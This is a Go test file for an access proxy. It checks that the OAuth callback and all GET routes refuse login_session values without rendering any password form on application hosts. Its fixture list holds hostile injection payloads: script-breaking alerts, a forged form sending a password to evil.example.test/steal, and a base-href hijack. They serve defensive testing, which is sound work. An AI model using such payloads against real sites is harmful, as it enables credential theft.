package access

import (
	"net/http"
	"net/http/httptest"
	"net/url"
	"regexp"
	"strings"
	"testing"

	"go.uber.org/zap"

	"github.com/openidx/openidx/internal/common/config"
	"github.com/openidx/openidx/internal/common/database"
	"github.com/openidx/openidx/internal/common/middleware"
	"github.com/openidx/openidx/internal/oauth"
)

// THE PROXY SERVES NO CREDENTIAL FORM.
//
// The access service answers on every hostname an edge forwards to it,
// including the hostname of each proxied application. A password typed into a
// page served there is typed on the application's origin, where the
// application's script can read it. So OpenIDX asks for a credential only on
// its own login page, which /oauth/authorize sends the browser to. The callback
// completes a sign-in and renders nothing, on every host.
//
// Driven through RegisterRoutes behind the middleware cmd/access-service
// mounts, as a browser meets them.

const (
	formTestIssuer = "https://auth.example.test"
	formTestDomain = "access.example.test"
	formTestApp    = "payroll.example.test"
)

// credentialFormRouter is the access service with no database. Redis is
// optional: a refusal must not need either.
func credentialFormRouter(t *testing.T, rc *database.RedisClient) http.Handler {
	t.Helper()
	cfg := &config.Config{
		Environment:       "production",
		OAuthIssuer:       formTestIssuer,
		AccessProxyDomain: formTestDomain,
	}
	return accessMainChain(t, NewService(nil, rc, cfg, zap.NewNop()), defaultOrgOnly{}, refuseBearerAPI)
}

// serveCallback sends GET /access/.auth/callback?query as a browser that
// addresses host, with any extra request headers.
func serveCallback(h http.Handler, host, query string, headers map[string]string) *httptest.ResponseRecorder {
	req := httptest.NewRequest(http.MethodGet, "/access/.auth/callback?"+query, nil)
	req.Host = host
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	w := httptest.NewRecorder()
	h.ServeHTTP(w, req)
	return w
}

// hostileLoginSessions are values a link can carry in login_session. None is
// the shape the OAuth service mints, and none may reach a page.
var hostileLoginSessions = []string{
	`</script><script>alert(document.domain)</script>`,
	`"></script><form action="https://evil.example.test/steal"><input name="password"></form>`,
	`</script><base href="https://evil.example.test/">`,
	`'-alert(1)-'`,
	`%3C/script%3E`,                // encoded twice: still not the shape
	strings.Repeat("A", 43),        // unpadded
	strings.Repeat("A", 42) + "==", // a shorter token
	strings.Repeat("A", 44) + "=",  // a longer one
	strings.Repeat("A", 43) + "=<", // trailing markup
	strings.Repeat("A", 20) + "+/" + strings.Repeat("A", 21) + "=", // standard base64, not URL-safe
	"8f14e45f-ceea-467f-a0e6-2d7d0a3e9b1c",                         // a UUID
	strings.Repeat("A", 43) + "=\n",
}

// assertRefusedWithoutForm checks a refusal of a login_session: a 400 that is
// not HTML, carries no markup, no word "password" and not the value, and is
// answered under one service-wide policy with no page nonce in it.
func assertRefusedWithoutForm(t *testing.T, where string, w *httptest.ResponseRecorder, value string) {
	t.Helper()
	if w.Code != http.StatusBadRequest {
		t.Errorf("%s, login_session %q: %d, want 400", where, value, w.Code)
	}
	if ct := w.Header().Get("Content-Type"); strings.HasPrefix(ct, "text/html") {
		t.Errorf("%s, login_session %q: answered as %q, want no HTML", where, value, ct)
	}
	body := w.Body.String()
	if strings.Contains(body, "<") || strings.Contains(strings.ToLower(body), "password") || strings.Contains(body, value) {
		t.Errorf("%s, login_session %q: the refusal carries markup, the word password or the value: %q", where, value, body)
	}
	if n := len(w.Header().Values("Content-Security-Policy")); n != 1 {
		t.Errorf("%s, login_session %q: %d Content-Security-Policy headers, want one", where, value, n)
	}
	if csp := w.Header().Get("Content-Security-Policy"); strings.Contains(csp, "'nonce-") {
		t.Errorf("%s, login_session %q: the refusal carries a page nonce: %q", where, value, csp)
	}
}

// The refused side. A login_session in the link is not a reason to render
// anything: not on the application's host, not on the service's own host, not
// on the issuer's, and not when an edge leaves Host empty and names the
// application in X-Forwarded-Host.
func TestTheCallbackServesNoSignInFormOnAnyHost(t *testing.T) {
	h := credentialFormRouter(t, nil)
	minted := oauth.GenerateRandomToken(32)

	for _, host := range []string{formTestApp, formTestDomain, "auth.example.test"} {
		for _, value := range append([]string{minted}, hostileLoginSessions...) {
			w := serveCallback(h, host, "login_session="+url.QueryEscape(value), nil)
			assertRefusedWithoutForm(t, "Host "+host, w, value)
		}
	}
	for _, value := range []string{minted, hostileLoginSessions[0]} {
		w := serveCallback(h, "", "login_session="+url.QueryEscape(value),
			map[string]string{"X-Forwarded-Host": formTestApp})
		assertRefusedWithoutForm(t, "X-Forwarded-Host "+formTestApp, w, value)
	}

	// The operator's service-wide policy reaches the refusal as it reaches every
	// other response: the callback has no policy of its own to put in its place.
	t.Setenv(middleware.CSPCustomEnvVar, "default-src 'self'; script-src 'self' 'unsafe-inline'")
	w := serveCallback(credentialFormRouter(t, nil), formTestApp, "login_session="+url.QueryEscape(minted), nil)
	if csp := w.Header().Get("Content-Security-Policy"); !strings.Contains(csp, "'unsafe-inline'") {
		t.Errorf("the refusal's policy is %q, want the operator's service-wide one", csp)
	}
}

// The refused side, with Redis present. A login_session beside a code and a
// state does not change how the callback decides: the state does, and an
// unknown state is refused as any unknown state is, with no page.
func TestTheCallbackWithALoginSessionAndACodeIsDecidedByTheCodeAlone(t *testing.T) {
	h := credentialFormRouter(t, proxyTestRedis(t))
	value := oauth.GenerateRandomToken(32)
	w := serveCallback(h, formTestApp,
		"login_session="+url.QueryEscape(value)+"&code=x&state=no-such-state", nil)
	if w.Code != http.StatusBadRequest || !strings.Contains(w.Body.String(), "invalid or expired state") {
		t.Errorf("%d %q, want 400 with \"invalid or expired state\"", w.Code, w.Body.String())
	}
	assertRefusedWithoutForm(t, "a code and an unknown state", w, value)
}

// fillPathParams replaces each registered path parameter with a placeholder,
// as driveAnonymously does, so a route can be requested by its pattern.
func fillPathParams(path string) string {
	parts := strings.Split(path, "/")
	for i, p := range parts {
		switch {
		case strings.HasPrefix(p, ":"):
			parts[i] = "00000000-0000-0000-0000-000000000000"
		case strings.HasPrefix(p, "*"):
			parts[i] = "probe/rest"
		}
	}
	return strings.Join(parts, "/")
}

// answerOnApplicationHost sends GET path?query to r as a browser that addresses
// an application's host and asks for a page. A handler that reaches for the
// nil database panics; the recorder then holds whatever it wrote before that,
// and that is what the caller checks.
func answerOnApplicationHost(r http.Handler, path, query string) (w *httptest.ResponseRecorder) {
	w = httptest.NewRecorder()
	defer func() { _ = recover() }()
	req := httptest.NewRequest(http.MethodGet, fillPathParams(path)+"?"+query, nil)
	req.Host = formTestApp
	req.Header.Set("Accept", "text/html")
	r.ServeHTTP(w, req)
	return w
}

// The derived refusal. Every GET the access service registers, asked on an
// application's host with a login_session in the link, answers no credential
// field. The surface is derived the way public_surface_test.go derives it, so a
// route added later that renders one fails here whatever its path.
func TestNoPublicAccessRouteServesACredentialField(t *testing.T) {
	r := buildPublicSurfaceRouter(t)
	routes := r.Routes()
	if len(routes) < 200 {
		t.Fatalf("RegisterRoutes produced only %d routes; the derivation is not seeing the service", len(routes))
	}
	field := regexp.MustCompile(`(?i)<input[^>]*type\s*=\s*"?password|autocomplete\s*=\s*"?(current-password|one-time-code)`)
	query := "login_session=" + url.QueryEscape(oauth.GenerateRandomToken(32))

	probed := 0
	for _, rt := range routes {
		if rt.Method != http.MethodGet {
			continue
		}
		probed++
		w := answerOnApplicationHost(r, rt.Path, query)
		if m := field.FindString(w.Body.String()); m != "" {
			t.Errorf("GET %s on an application's host answers a credential field: %q", rt.Path, m)
		}
	}
	// A derivation over too few GET routes would pass without looking.
	if probed < 100 {
		t.Fatalf("only %d GET routes were probed; the derivation is not seeing the service", probed)
	}
}
